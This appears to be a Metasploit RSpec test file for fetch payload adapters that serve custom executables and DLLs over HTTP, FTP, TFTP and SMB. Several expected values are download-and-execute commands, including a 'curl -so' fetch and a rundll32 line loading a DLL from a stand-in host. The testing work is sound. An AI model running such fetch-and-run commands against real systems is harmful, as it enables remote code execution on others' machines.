require 'spec_helper'
require 'network_interface'
require 'tempfile'

RSpec.describe Msf::Payload::Adapter::Fetch do
  let(:custom_class) { Class.new(Msf::Payload).include(Msf::Payload::Single).include(Msf::Payload::CustomExecutable) }
  let(:custom_payload) { custom_class.new('Platform' => %w[linux win], 'Arch' => ARCH_ANY) }
  let(:payload_template) { adapted_platform == 'win' ? 'template_x64_windows.exe' : 'template_x64_linux.bin' }
  let(:mismatched_template) { adapted_platform == 'win' ? 'template_x86_windows.exe' : 'template_x86_linux.bin' }
  let(:payload_bytes) { File.binread(File.join(Msf::Config.data_directory, 'templates', payload_template)) }
  let(:replacement_bytes) { payload_bytes + 'replacement' }
  let(:payload_file) do
    Tempfile.new('custom-fetch').tap do |file|
      file.binmode
      file.write(payload_bytes)
      file.flush
    end
  end
  let(:adapted_arch) { ARCH_X64 }
  let(:adapted_platform) { 'linux' }
  let(:fetch_mixin) { described_class::HTTP }
  let(:platform_mixin) { described_class::LinuxOptions }
  let(:payload_class) { Class.new(custom_class).include(fetch_mixin).include(platform_mixin) }

  subject(:payload) do
    payload_class.new(
      'Platform' => adapted_platform,
      'Arch' => ARCH_CMD,
      'AdaptedPlatform' => adapted_platform,
      'AdaptedArch' => adapted_arch
    )
  end

  before do
    payload.datastore['PAYLOAD'] = 'cmd/linux/http/x64/custom'
    payload.datastore['PAYLOADFILE'] = payload_file.path
    payload.datastore['FETCH_SRVHOST'] = '192.0.2.1'
    payload.datastore['FETCH_URIPATH'] = 'custom-file'
    payload.datastore['FETCH_PIPE'] = false
    payload.datastore['DisablePayloadHandler'] = false
  end

  after { payload_file.close! }

  shared_examples 'a custom executable fetch' do
    it 'accepts the architecture-independent custom executable' do
      expect(payload.compatible?(custom_payload)).to be(true)
    end

    it 'requires an explicit fetch server address' do
      expect(payload.options['FETCH_SRVHOST'].required).to be(true)
    end

    it 'does not expose executable-generation options' do
      expect(payload.options.keys.grep(/\A(?:EXE|MSI)::/)).to be_empty
    end

    it 'stages the original file bytes' do
      payload.generate

      expect(payload.instance_variable_get(:@srv_resources).first[:data]).to eq(payload_bytes)
    end

    it 'does not wrap the file in another executable' do
      expect(payload).not_to receive(:generate_payload_exe)
      payload.generate
    end

    it 'does not add shellcode prepend stubs' do
      expect(payload).not_to receive(:apply_prepends)
      payload.generate_complete
    end

    it 'preserves the enabled payload handler' do
      payload.generate

      expect(payload.datastore['DisablePayloadHandler']).to be(false)
    end

    it 'keeps the no-session handler' do
      expect(payload.handler_klass).to eq(Msf::Handler::None)
    end

    it 'replaces its served bytes when generated again' do
      payload.generate
      payload_file.rewind
      payload_file.truncate(0)
      payload_file.write(replacement_bytes)
      payload_file.flush
      payload.generate

      expect(payload.instance_variable_get(:@srv_resources).map { |entry| entry[:data] }).to eq([replacement_bytes])
    end

    it 'rejects a mismatched architecture before staging the file' do
      payload.datastore['PAYLOADFILE'] = File.join(Msf::Config.data_directory, 'templates', mismatched_template)

      expect(payload).not_to receive(:add_srv_entry)
      expect { payload.generate }.to raise_error(RuntimeError, %r{Invalid PAYLOADFILE for #{adapted_platform}/x64: File architecture is x86})
    end
  end

  context 'with HTTP' do
    include_examples 'a custom executable fetch'

    it 'preserves the bytes for an architecture-resolved request' do
      expect(payload.generate(dynamic_arch: false, arch: ARCH_X64)).to eq(payload_bytes)
    end

    context 'with FETCH_PIPE' do
      before { payload.datastore['FETCH_PIPE'] = true }

      it 'stages both the unchanged file and the fetch command' do
        payload.generate

        expect(payload.instance_variable_get(:@srv_resources).map { |entry| entry[:data] }).to match([
          payload_bytes,
          a_string_starting_with('curl -so ')
        ])
      end
    end

    context 'after generating a valid file' do
      before do
        payload.generate
        payload.datastore['PAYLOADFILE'] = File.join(Msf::Config.data_directory, 'templates', mismatched_template)
      end

      it 'clears the previous resources when the replacement fails validation' do
        expect { payload.generate }.to raise_error(RuntimeError, /File architecture is x86/)

        expect(payload.instance_variable_get(:@srv_resources)).to be_empty
      end
    end

    context 'with a multi-architecture adapter' do
      let(:adapted_arch) { ARCH_ANY }

      it 'does not advertise a single custom file as architecture-independent' do
        expect(payload.compatible?(custom_payload)).to be(false)
      end

      it 'rejects direct generation before staging the custom file' do
        expect(payload).not_to receive(:add_srv_entry)
        expect { payload.generate }.to raise_error(RuntimeError, /Custom fetch payloads require a fixed architecture/)
      end
    end
  end

  context 'with HTTPS' do
    let(:fetch_mixin) { described_class::Https }

    include_examples 'a custom executable fetch'
  end

  context 'with FTP' do
    let(:fetch_mixin) { described_class::FTP }

    include_examples 'a custom executable fetch'
  end

  context 'with TFTP' do
    let(:fetch_mixin) { described_class::TFTP }

    include_examples 'a custom executable fetch'
  end

  context 'with SMB' do
    let(:adapted_platform) { 'win' }
    let(:fetch_mixin) { described_class::SMB }
    let(:payload_class) { Class.new(custom_class).include(fetch_mixin) }
    let(:payload_template) { 'template_x64_windows.dll' }
    let(:mismatched_template) { 'template_x86_windows.dll' }

    include_examples 'a custom executable fetch'

    it 'defaults to a DLL filename' do
      expect(payload.datastore['FETCH_FILENAME']).to eq('test.dll')
    end

    it 'loads the supplied DLL with the existing rundll32 command' do
      expect(payload.generate).to eq('rundll32 \\\\192.0.2.1\\custom-file\\test.dll,0')
    end

    it 'rejects an EXE before staging it' do
      payload.datastore['PAYLOADFILE'] = File.join(Msf::Config.data_directory, 'templates', 'template_x64_windows.exe')

      expect(payload).not_to receive(:add_srv_entry)
      expect { payload.generate }.to raise_error(RuntimeError, /Windows SMB fetch requires a PE DLL/)
    end

    context 'with AArch64' do
      let(:adapted_arch) { ARCH_AARCH64 }
      let(:payload_template) { 'template_aarch64_windows.dll' }

      it 'stages the matching DLL unchanged' do
        payload.generate

        expect(payload.instance_variable_get(:@srv_resources).first[:data]).to eq(payload_bytes)
      end

      it 'rejects an x64 DLL' do
        payload.datastore['PAYLOADFILE'] = File.join(Msf::Config.data_directory, 'templates', 'template_x64_windows.dll')

        expect { payload.generate }.to raise_error(RuntimeError, %r{Invalid PAYLOADFILE for win/aarch64: File architecture is x64})
      end
    end
  end

  describe 'non-custom payload compatibility' do
    let(:native_class) { Class.new(Msf::Payload) }

    it 'still accepts a matching native architecture' do
      expect(payload.compatible?(native_class.new('Platform' => 'linux', 'Arch' => ARCH_X64))).to be(true)
    end

    it 'still rejects a different native architecture' do
      expect(payload.compatible?(native_class.new('Platform' => 'linux', 'Arch' => ARCH_X86))).to be(false)
    end

    it 'still rejects an incompatible custom-file platform' do
      expect(payload.compatible?(custom_class.new('Platform' => 'win', 'Arch' => ARCH_ANY))).to be(false)
    end

    it 'preserves architecture matching for existing custom shellcode stages' do
      shellcode = Class.new(Msf::Payload).include(Msf::Payload::Custom).new('Platform' => 'linux', 'Arch' => ARCH_X86)

      expect(payload.compatible?(shellcode)).to be(false)
    end

    it 'does not make custom files compatible with unrelated adapters' do
      adapter = Class.new(Msf::Payload).include(Msf::Payload::Adapter).new('AdaptedPlatform' => 'linux', 'AdaptedArch' => ARCH_X64)

      expect(adapter.compatible?(custom_payload)).to be(false)
    end

    context 'with a multi-architecture adapter' do
      let(:adapted_arch) { ARCH_ANY }

      it 'preserves compatibility with native multi-architecture payloads' do
        expect(payload.compatible?(native_class.new('Platform' => 'linux', 'Arch' => ARCH_ANY))).to be(true)
      end

      it 'still rejects fixed-architecture native payloads' do
        expect(payload.compatible?(native_class.new('Platform' => 'linux', 'Arch' => ARCH_X64))).to be(false)
      end
    end
  end
end
